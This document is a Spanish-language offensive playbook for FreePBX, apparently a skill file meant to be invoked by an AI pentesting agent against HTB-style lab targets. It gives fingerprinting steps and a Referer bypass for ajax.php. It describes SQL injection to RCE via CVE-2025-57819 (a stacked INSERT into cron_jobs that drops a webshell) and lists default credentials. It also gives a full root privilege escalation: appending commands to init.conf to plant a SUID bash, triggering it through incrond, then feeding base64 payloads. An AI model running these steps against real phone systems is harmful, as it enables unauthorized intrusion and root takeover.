---
name: playbook-freepbx
description: "FreePBX exploitation playbook (TALOS, lab-validated): fingerprint (Apache/CentOS, load_version), ajax.php Referer requirement, SQLi->RCE CVE-2025-57819 to webshell as asterisk, default creds, and incrond-based root privesc. Invoke when a target fingerprints as FreePBX."
phase: exploitation
offensive: true
tags: [playbook, freepbx, voip, rce, cve-2025-57819]
---

# PLAYBOOK — FreePBX (probado en laboratorio)

Huella: Apache/CentOS, título "FreePBX Administration", HTML con
`?load_version=X.Y.Z.W`, 443 redirige a `/admin`. Puertos típicos: 22 + 80→443.
Vhost frecuente: `<nombre>.htb` en Host header (probar `--resolve`).

## Rutas
- `/admin/config.php` — login form POST `username`,`password` (cookie PHPSESSID + lang).
- `/admin/ajax.php` — AJAX API. **Exige Referer propio** (`-e https://<vhost>/admin/config.php`); sin él devuelve 403 "Referrer".
- `/ucp` — portal usuario; puede estar colgado/roto (2 timeouts = dejar, P9).

## Vectores probados
| vector | versión | material | resultado |
| --- | --- | --- | --- |
| SQLi→RCE CVE-2025-57819 (endpoint ajax, param `brand`, stacked INSERT cron_jobs → webshell en <60s como asterisk) | < 16.0.89 | PoC guardado en notes/ | SUCCESS |
| creds default admin:{admin,sangoma,freepbx} / asterisk:asterisk | 16.0.40.7 | — | sin señal |

## Privesc (appliance CentOS FreePBX)
- incrond `/etc/incron.d/legacy` vigila `/var/spool/asterisk/sysadmin/dahdi_restart` → root ejecuta init que **sourcea `/etc/dahdi/init.conf`** (asterisk-writable).
- Payload: append `cp /bin/bash <docroot>/sh; chmod u+s <docroot>/sh; id > <docroot>/.chk` a init.conf, luego `echo restart$RANDOM > /var/spool/asterisk/sysadmin/dahdi_restart`, esperar ~10-30 s.
- SUID bash: ejecutar con `-p`. Quoting: `sh -p -c` solo toma un token → para multi-comando usar stdin: `echo <b64>|base64 -d|<docroot>/sh -p`.

## Gotchas
1. Referer obligatorio en ajax.php (403 sin él).
2. Esperas duras: cron ~60 s; incron ~10-30 s. Aprovechar la espera para preparar lo siguiente.
3. El INSERT en cron_jobs puede devolver 500 y aun así commitear.
4. Probar siempre IP directa y vhost .htb.
